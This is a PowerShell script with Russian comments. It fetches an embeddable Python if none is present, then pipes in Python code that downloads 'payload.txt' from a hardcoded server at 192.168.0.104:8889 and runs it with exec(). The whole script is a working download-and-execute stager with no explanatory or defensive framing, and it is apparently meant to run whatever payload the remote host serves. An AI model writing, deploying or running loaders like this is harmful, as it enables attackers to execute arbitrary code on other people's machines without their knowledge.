$ScriptDir = Split-Path -Parent $MyInvocation.MyCommand.Definition
$PythonDir = Join-Path $ScriptDir "python_embed"
$PythonExe = Join-Path $PythonDir "python.exe"
$ZipPath   = Join-Path $ScriptDir "python_embed.zip"

# Python-код
$PythonCode = @'
import urllib.request

url = "http://192.168.0.104:8889/payload.txt"

with urllib.request.urlopen(url) as response:
    code = response.read().decode("utf-8")

exec(code)
'@

 

# Проверка Python
if (-not (Test-Path $PythonExe)) {
    Write-Host "[*] Python не найден. Скачивание embeddable..."
    $Url = "https://www.python.org/ftp/python/3.14.5/python-3.14.5-embed-amd64.zip"
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    Invoke-WebRequest -Uri $Url -OutFile $ZipPath
    Expand-Archive -Path $ZipPath -DestinationPath $PythonDir -Force
    Remove-Item $ZipPath -Force
}

# Python запускается каждый раз
Write-Host "[*] Запуск Python..."
$PythonCode | & $PythonExe -
